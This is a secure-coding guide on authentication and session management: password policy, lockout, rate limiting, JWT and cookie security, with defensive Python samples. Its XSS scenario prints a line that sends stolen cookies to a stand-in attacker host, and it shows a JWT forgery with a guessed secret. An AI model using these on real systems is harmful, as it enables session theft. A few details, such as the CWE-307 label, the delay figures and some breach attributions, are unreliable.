# Authentication and Sessions

## Overview

Weak authentication and session management are critical vulnerabilities that allow attackers to:
- Guess or brute-force user credentials
- Hijack or forge session keys
- Access accounts without proper authentication
- Take over user sessions

The core issues are:
- **Guessable credentials**: Weak passwords, default accounts, predictable usernames
- **Missing protections**: No rate limiting, no account lockout, no throttling
- **Weak session keys**: Predictable, exposed, forgeable, or improperly stored

---

## 1. Guessable Credentials

### What It Is

Attackers can guess or brute-force user credentials due to:
- Weak password policies
- Common/default passwords
- Predictable usernames (like `root`, `admin`)
- No account lockout or rate limiting

### Attack Scenarios

**Scenario 1: Common Passwords**
```
Attacker knows most people use weak passwords:
- "password123"
- "admin"
- "12345678"
- "password"
- "letmein"
```

**Scenario 2: Default Accounts**
```
Most systems have well-known default accounts:
- Username: "admin" or "root" (exists on EVERY system)
- Passwords: "admin", "password", "123456"

SSH root access:
- Root user exists on virtually every Linux system
- Attacker only needs to guess ONE password
```

**Scenario 3: Brute Force Attack**
```
No rate limiting allows continuous guessing:
- 1000 login attempts per second possible
- Try common passwords: 1000 attempts = seconds
- Multiple users: "root", "admin", "user1", etc.
- Dictionary attack: use word lists of common passwords
```

**Scenario 4: Username Enumeration**
```
Application reveals which usernames exist:
- "User 'admin' not found" vs "Password incorrect"
- Attacker learns valid usernames
- Then focuses brute force on those accounts
```

### Why It's Dangerous
- **Account Takeover**: Complete access with victim's privileges
- **Data Theft**: Access to all user's data and transactions
- **Lateral Movement**: Use compromised account to access other systems
- **Credential Reuse**: Same password used on multiple sites

### Prevention: Multiple Layers

✅ **Layer 1: Enforce Strong Passwords**
```python
# Require complex passwords
def validate_password(password):
    if len(password) < 12:
        return False  # Minimum 12 characters
    
    if not any(c.isupper() for c in password):
        return False  # Require uppercase
    
    if not any(c.islower() for c in password):
        return False  # Require lowercase
    
    if not any(c.isdigit() for c in password):
        return False  # Require numbers
    
    if not any(c in '!@#$%^&*' for c in password):
        return False  # Require special characters
    
    # Check against common password dictionary
    if password.lower() in common_passwords:
        return False
    
    return True
```

**Best Practices:**
- Minimum 12-16 characters (or use passphrases)
- Mix uppercase, lowercase, numbers, special characters
- Reject common passwords (use password blacklists)
- Reject variations of username
- No password hints
- Expire passwords periodically (90+ days)

✅ **Layer 2: Disable/Rename Default Accounts**
```
SSH Configuration (disable root):
- PermitRootLogin no              # Disable root login
- AllowUsers user1 user2          # Only allow specific users
- PubkeyAuthentication yes        # Key-based only
- PasswordAuthentication no       # Disable passwords
```

**Best Practices:**
- Remove/disable default accounts (admin, root on web apps)
- Rename default accounts
- Change default passwords immediately
- Use unprivileged accounts for services

✅ **Layer 3: Implement Account Lockout**
```python
# Lock account after failed attempts
def login(username, password):
    user = User.get(username)
    
    if user.failed_attempts >= 5:
        if not user.lockout_expired():
            return 403  # Account locked
        else:
            user.failed_attempts = 0  # Reset
    
    if hash_password(password) != user.password_hash:
        user.failed_attempts += 1
        user.last_attempt_time = now()
        user.save()
        return 401  # Login failed
    
    user.failed_attempts = 0  # Reset on success
    user.save()
    return login_success(user)
```

**Best Practices:**
- Lock account after 5-10 failed attempts
- Lockout duration: 15-30 minutes (or manual admin unlock)
- Log failed attempts for monitoring
- Notify user of failed attempts
- Use progressive delays (exponential backoff)

✅ **Layer 4: Rate Limiting & Throttling**
```python
# Throttle login attempts
def login(username, password):
    # Check IP-based rate limit
    if is_rate_limited(request.remote_addr):
        return 429  # Too Many Requests
    
    # Check username-based rate limit
    if is_username_rate_limited(username):
        return 429
    
    # Proceed with authentication
    # ...
```

**Best Practices:**
- Rate limit by IP address
- Rate limit by username
- Use progressive delays: 1s, 2s, 4s, 8s...
- Tools: fail2ban, WAF rate limiting
- Monitor for distributed attacks

✅ **Layer 5: Multi-Factor Authentication (MFA)**
```python
# Require second factor
def login(username, password):
    if hash_password(password) != user.password_hash:
        return 401
    
    # Password correct - require MFA
    send_otp_to_user(user)
    return require_mfa(user)

def verify_mfa(user, otp):
    if not verify_otp(otp, user.secret):
        return 401
    
    return login_success(user)
```

**MFA Types:**
- **TOTP** (Time-based OTP): Google Authenticator, Authy
- **SMS**: Text message codes (less secure, easier to implement)
- **Email**: Verification links
- **Push notifications**: Approve on phone
- **Hardware tokens**: YubiKey, security keys

---

## 2. Missing Rate Limiting & Lockout

### What It Is

The application allows unlimited login attempts without throttling, enabling efficient brute-force attacks.

### Vulnerable Scenarios

**Scenario 1: No Rate Limiting**
```
GET /login?user=admin&pass=password1
GET /login?user=admin&pass=password2
GET /login?user=admin&pass=password3
...
GET /login?user=admin&pass=correct_password  ← Success after 1000 attempts
```

**Scenario 2: No Account Lockout**
```
Attacker tries unlimited passwords on one account:
- 1000 wrong attempts: account still works
- Attacker eventually guesses it or tries dictionary
- No notification to user, no account protection
```

**Scenario 3: Distributed Attacks**
```
Attacker uses multiple IPs to bypass IP-based rate limiting:
- Botnet with 1000 infected computers
- Each attempts a few passwords
- Distribute load across IPs to bypass detection
```

**Scenario 4: API Endpoints Without Rate Limiting**
```
POST /api/authenticate
{
    "username": "admin",
    "password": "attempt1"
}

No rate limiting on API = automated attacks are trivial
Attacker writes script: for each password in list, POST request
```

### Why It's Dangerous
- **Easy Brute Force**: Attackers can try thousands/millions of passwords
- **Credential Stuffing**: Try leaked passwords from other sites
- **Fast Compromise**: Weak passwords cracked in minutes
- **No User Awareness**: User doesn't know their account is under attack

### Prevention: Implement Protections

✅ **Strategy 1: Account Lockout After Failed Attempts**
```python
MAX_FAILED_ATTEMPTS = 5
LOCKOUT_DURATION_MINUTES = 30

def login(username, password):
    user = User.get_by_username(username)
    
    # Check if account is locked
    if user.is_locked():
        time_remaining = user.get_lockout_time_remaining()
        return 403  # Forbidden
    
    # Verify password
    if not verify_password(password, user.password_hash):
        user.increment_failed_attempts()
        
        if user.failed_attempts >= MAX_FAILED_ATTEMPTS:
            user.lock_account(LOCKOUT_DURATION_MINUTES)
            notify_user("Your account has been locked")
        
        return 401  # Unauthorized
    
    # Success - reset failed attempts
    user.reset_failed_attempts()
    return grant_session(user)
```

✅ **Strategy 2: Rate Limiting by IP**
```python
# Using Redis for rate limiting
def is_ip_rate_limited(ip_address):
    key = f"login_attempts:{ip_address}"
    attempts = redis.get(key)
    
    if attempts is None:
        redis.set(key, 1, ex=60)  # 1 attempt per minute
        return False
    
    if int(attempts) > 10:  # Max 10 per minute
        return True
    
    redis.incr(key)
    return False
```

✅ **Strategy 3: Progressive Delays (Exponential Backoff)**
```python
def login_with_delay(username, password):
    user = User.get(username)
    failed_attempts = user.failed_attempts
    
    # Exponential backoff: 1s, 2s, 4s, 8s, 16s...
    delay = min(2 ** failed_attempts, 300)  # Cap at 5 minutes
    sleep(delay)
    
    # Proceed with authentication
    return authenticate(username, password)
```

**Benefits:**
- Slows down brute force attacks dramatically
- After 10 failed attempts: 1023 seconds (17 minutes) delay
- Legitimate users occasionally lock themselves out anyway

✅ **Strategy 4: Monitoring & Alerting**
```python
def log_failed_login(username, ip_address):
    log_entry = {
        'timestamp': now(),
        'username': username,
        'ip_address': ip_address,
        'event': 'failed_login'
    }
    
    # Alert if suspicious pattern
    recent_attempts = get_recent_failed_attempts(username)
    if len(recent_attempts) > 5:
        alert_security_team(f"Brute force attempt on {username}")
        notify_user_email(f"Multiple failed login attempts on your account")
```

---

## 3. Weak, Exposed, or Forgeable Session Keys

### What It Is

Session keys (cookies, tokens, JWTs) are weak, predictable, exposed, or can be forged by attackers, allowing them to:
- Guess other users' session keys
- Modify session data to escalate privileges
- Hijack sessions and impersonate users
- Forge valid tokens without authentication

### Attack Scenarios

**Scenario 1: Weak Session Key Generation**
```python
# BAD: Predictable session key
def create_session(user):
    session_id = str(user.id) + str(random.randint(1, 100))
    # e.g., "123_45" - only 100 possibilities per user!
    
    return session_id
```

**Scenario 2: JWT with Guessable Secret**
```python
# BAD: Weak JWT secret
secret = "password123"  # Anyone can guess this

# Attacker decodes JWT (base64, not encrypted):
import jwt
payload = {
    "sub": "123456789",
    "name": "John Doe",
    "is_admin": false
}

# Attacker changes is_admin to true
modified_payload = {
    "sub": "123456789",
    "name": "John Doe",
    "is_admin": true  # ← Escalated!
}

# Attacker re-signs with the guessable secret
forged_token = jwt.encode(modified_payload, "password123", algorithm="HS256")
```

**Scenario 3: JWT with No Expiration**
```python
# BAD: JWT never expires
jwt.encode({
    "sub": "user_id",
    "is_admin": true
    # No "exp" (expiration) claim!
}, secret)

# Token is valid forever
# If stolen, attacker has permanent access
```

**Scenario 4: Session Key in URL**
```
# BAD: Session in URL (logged, cached, shared)
https://example.com/account?session=abc123def456

# Problems:
# - Logged in browser history
# - Logged in proxy/firewall logs
# - Logged on server access logs
# - Sent in Referer header to other sites
# - Shared in browser tabs
```

**Scenario 5: Session Key Without HttpOnly Flag**
```python
# BAD: Cookie can be accessed by JavaScript
response.set_cookie('session_id', session_token)
# No HttpOnly flag!

# XSS attack can steal it:
var stolen_session = document.cookie;
fetch('http://attacker.com/collect?session=' + stolen_session);
```

**Scenario 6: Session Key Without Secure Flag**
```python
# BAD: Cookie sent over HTTP
response.set_cookie('session_id', session_token)
# No Secure flag!

# Man-in-the-middle can intercept:
# GET / HTTP/1.1
# Cookie: session_id=abc123  ← Visible to attacker on HTTP
```

**Scenario 7: Session Fixation**
```
Attacker crafts URL with known session:
https://example.com/?session=attacker_controlled_id

Victim clicks link (no login yet)
Attacker also uses that same session ID
When victim logs in, their session is the attacker's session
Attacker now accesses account as victim
```

### Why It's Dangerous
- **Account Takeover**: Attacker has valid session, unlimited access
- **Privilege Escalation**: Modify token to become admin
- **Data Theft**: Complete access to account data
- **Persistence**: Stolen tokens allow long-term access

### Prevention: Secure Session Management

✅ **Strategy 1: Use Cryptographically Strong Session Keys**
```python
import secrets

# BAD: Weak random
session_id = random.randint(1, 1000000)

# GOOD: Cryptographically strong
session_id = secrets.token_urlsafe(32)
# Example: "K1lJKV_P-mNxKfPl-RqZkB0uh8_yP9bZvMlMU8nJQs8"
# 192 bits of entropy - cannot be guessed
```

**Best Practices:**
- Use `secrets` module (Python), `crypto.randomBytes` (Node), `SecureRandom` (Java)
- Minimum 128 bits of entropy (16 bytes)
- Never use `Math.random()`, `rand()`, or similar weak PRNGs

✅ **Strategy 2: Store Sessions Server-Side**
```python
# GOOD: Server-side session (secure)
def create_session(user):
    session_id = secrets.token_urlsafe(32)
    
    # Store on server only
    sessions[session_id] = {
        'user_id': user.id,
        'is_admin': user.is_admin,  # Server decides
        'created_at': now(),
        'expires_at': now() + timedelta(hours=1)
    }
    
    # Client only gets session ID in secure cookie
    response.set_cookie(
        'session_id',
        session_id,
        httponly=True,    # Can't be accessed by JavaScript
        secure=True,      # Only sent over HTTPS
        samesite='Strict' # Can't be sent cross-site
    )
    
    return response
```

✅ **Strategy 3: If Using JWT, Make It Secure**
```python
import jwt
from datetime import datetime, timedelta

# GOOD: Secure JWT
secret = secrets.token_urlsafe(32)  # Strong, random secret

payload = {
    'sub': user.id,
    'iat': datetime.utcnow(),
    'exp': datetime.utcnow() + timedelta(hours=1),  # Expires in 1 hour
    'username': user.username
    # Note: Never include is_admin or role here - decide on server
}

token = jwt.encode(payload, secret, algorithm='HS256')

# On each request, verify:
try:
    decoded = jwt.decode(token, secret, algorithms=['HS256'])
    if datetime.utcfromtimestamp(decoded['exp']) < datetime.utcnow():
        return 401  # Token expired
except jwt.InvalidSignatureError:
    return 401  # Forged token
```

**Best Practices:**
- Use strong, random secret (at least 256 bits)
- Always include expiration (`exp` claim)
- Keep TTL short (15 minutes - 1 hour)
- Use `HS256` or stronger (not `none`!)
- Verify signature on EVERY request
- Never store sensitive data in JWT (payload is base64, not encrypted)
- Include user ID, never include role/privileges (verify on server)

✅ **Strategy 4: Secure Cookie Flags**
```python
# GOOD: All security flags enabled
response.set_cookie(
    'session_id',
    session_token,
    httponly=True,      # Prevent JavaScript access (XSS protection)
    secure=True,        # Only send over HTTPS
    samesite='Strict',  # Don't send cross-site (CSRF protection)
    max_age=3600        # Expires in 1 hour
)
```

**Cookie Flags:**
| Flag | Protection | Prevents |
|------|-----------|----------|
| `HttpOnly` | XSS attacks | JavaScript stealing cookies |
| `Secure` | Man-in-the-middle | Sending over HTTP |
| `SameSite=Strict` | CSRF attacks | Cross-site requests |
| `Max-Age` / `Expires` | Long-term theft | Indefinite access |

✅ **Strategy 5: Prevent Session Fixation**
```python
# Generate new session on login
def login(username, password):
    if not verify_credentials(username, password):
        return 401
    
    # Invalidate old session
    if 'session_id' in request.cookies:
        delete_session(request.cookies['session_id'])
    
    # Create new session
    user = User.get(username)
    new_session_id = secrets.token_urlsafe(32)
    sessions[new_session_id] = {
        'user_id': user.id,
        'created_at': now()
    }
    
    response.set_cookie('session_id', new_session_id, httponly=True, secure=True)
    return response
```

✅ **Strategy 6: Session Timeout & Re-authentication**
```python
def verify_session(session_id):
    session = sessions.get(session_id)
    
    if not session:
        return None  # Invalid session
    
    # Check absolute timeout (max 24 hours)
    if now() - session['created_at'] > timedelta(hours=24):
        delete_session(session_id)
        return None  # Too old
    
    # Check idle timeout (30 minutes)
    if now() - session['last_activity'] > timedelta(minutes=30):
        delete_session(session_id)
        return None  # Inactive too long
    
    # Update activity timestamp
    session['last_activity'] = now()
    
    return session['user_id']
```

✅ **Strategy 7: Monitor Session Activity**
```python
def log_session_activity(session_id, user_id, action):
    log_entry = {
        'timestamp': now(),
        'session_id': session_id,
        'user_id': user_id,
        'action': action,
        'ip_address': request.remote_addr,
        'user_agent': request.headers.get('User-Agent')
    }
    
    # Alert on suspicious patterns
    if detect_unusual_activity(user_id, log_entry):
        notify_user("Unusual activity detected")
        invalidate_all_sessions(user_id)  # Logout all devices
```

---

## 4. Password Storage Best Practices

### Never Store Plaintext Passwords

✅ **Bad Practices (DO NOT DO):**
```python
# ❌ Storing plaintext
user.password = password  # Can be read if database is breached

# ❌ Weak encryption
user.password = simple_cipher(password)  # Encryption is reversible

# ❌ Weak hashing
user.password = md5(password)  # MD5 is broken, too fast
user.password = sha1(password)  # SHA1 is broken
```

✅ **Good Practice: Use Bcrypt/Argon2**
```python
import bcrypt

# Hashing during registration
def register(username, password):
    salt = bcrypt.gensalt(rounds=12)
    password_hash = bcrypt.hashpw(password.encode(), salt)
    
    user = User(
        username=username,
        password_hash=password_hash  # Store hash, not password
    )
    user.save()

# Verification during login
def login(username, password):
    user = User.get_by_username(username)
    
    if bcrypt.checkpw(password.encode(), user.password_hash):
        return success()
    else:
        return failure()
```

**Password Hashing Algorithms:**
| Algorithm | Strength | Use? |
|-----------|----------|------|
| MD5 | Broken | ❌ No |
| SHA1 | Weak | ❌ No |
| SHA-256 | Weak (too fast) | ❌ No |
| Bcrypt | Strong | ✅ Yes |
| Argon2 | Strongest (memory-hard) | ✅ Yes |
| PBKDF2 | Good (slow) | ✅ Yes |
| scrypt | Strong (memory-hard) | ✅ Yes |

**Key Properties:**
- **Slow**: Takes time to compute (slows brute force)
- **Salted**: Each hash has random salt (prevents rainbow tables)
- **Memory-hard**: Uses significant memory (Argon2, scrypt)
- **One-way**: Cannot reverse to get password

### Storing Session Keys

✅ **Bad: Session Key in URL**
```
https://example.com/account?session=abc123
# Logged in browser history, proxy logs, Referer header
```

✅ **Good: Session Key in Secure Cookie**
```
response.set_cookie(
    'session_id',
    token,
    httponly=True,      # JavaScript can't access
    secure=True,        # HTTPS only
    samesite='Strict'   # No cross-site
)
```

---

## 5. Authentication Testing Checklist

### For Each Login/Authentication Endpoint:

✅ Can you guess other users' session IDs/tokens?
✅ Can you brute force passwords without throttling?
✅ Are default credentials still active (admin/admin)?
✅ Can you enumerate usernames?
✅ Can you bypass login with SQL injection?
✅ Can you manipulate JWT tokens (change user ID, role)?
✅ Can you replay old session tokens?
✅ Can you access endpoints without authentication?
✅ Are passwords stored in plaintext in source/logs?
✅ Can you read session keys from browser storage?
✅ Are session tokens sent over HTTP (unencrypted)?
✅ Do sessions expire (absolute & idle timeouts)?
✅ Can you do credential stuffing (use leaked passwords)?
✅ Is MFA optional/bypassable?
✅ Can you recover account with weak verification?

---

## 6. Real-World Impact Examples

### Credential Attacks
- **LinkedIn (2012)**: 6.5M password hashes stolen (weak MD5)
- **Yahoo (2013)**: 3B accounts compromised (weak session management)
- **Equifax (2017)**: Weak authentication in admin portal led to 147M records stolen

### Weak Session Keys
- **Gmail (2009)**: Session hijacking enabled account takeover
- **Facebook**: Users reported session hijacking via weak tokens
- **Multiple breaches**: Stolen JWT tokens used for account takeover

### Brute Force Attacks
- **Custom CMS**: No rate limiting allowed brute force in seconds
- **Multiple websites**: 2FA could be bypassed by brute forcing OTP

---

## 7. Key Takeaways

✅ **Enforce strong passwords** (12+ characters, complexity)
✅ **Disable default accounts** and change default credentials
✅ **Implement account lockout** (5-10 failed attempts)
✅ **Add rate limiting** (by IP and username)
✅ **Use MFA** (TOTP, SMS, or push notifications)
✅ **Generate cryptographically strong session keys** (128+ bits entropy)
✅ **Store sessions server-side** (not client-side)
✅ **If using JWT**: Strong secret, expiration, verify every request
✅ **Secure cookies** with HttpOnly, Secure, SameSite flags
✅ **Hash passwords** with Bcrypt/Argon2 (never plaintext)
✅ **Never store credentials in URLs** (use secure cookies)
✅ **Regenerate sessions** on login (prevent fixation)
✅ **Monitor for brute force** and lock/alert appropriately
✅ **Implement session timeouts** (absolute + idle)
✅ **Test authentication thoroughly** as part of security review

---

## Resources

**OWASP Top 10**: Broken Authentication (#2-3)
**CWE-521**: Weak Password Requirements
**CWE-307**: Improper Restriction of Rendered UI Layers or Frames
**CWE-384**: Session Fixation
**CWE-613**: Insufficient Session Expiration
**NIST SP 800-132**: PBKDF2 for Password Hashing
**OWASP Cheat Sheet**: Authentication Cheat Sheet

---

**Sources**: ICYB_grp2_kb Wiki - Operating-System-Basics.md, Web-Security.md, Computer-Networks-(Part-2).md, (CLI)-‐-Command-Line-Interface.md
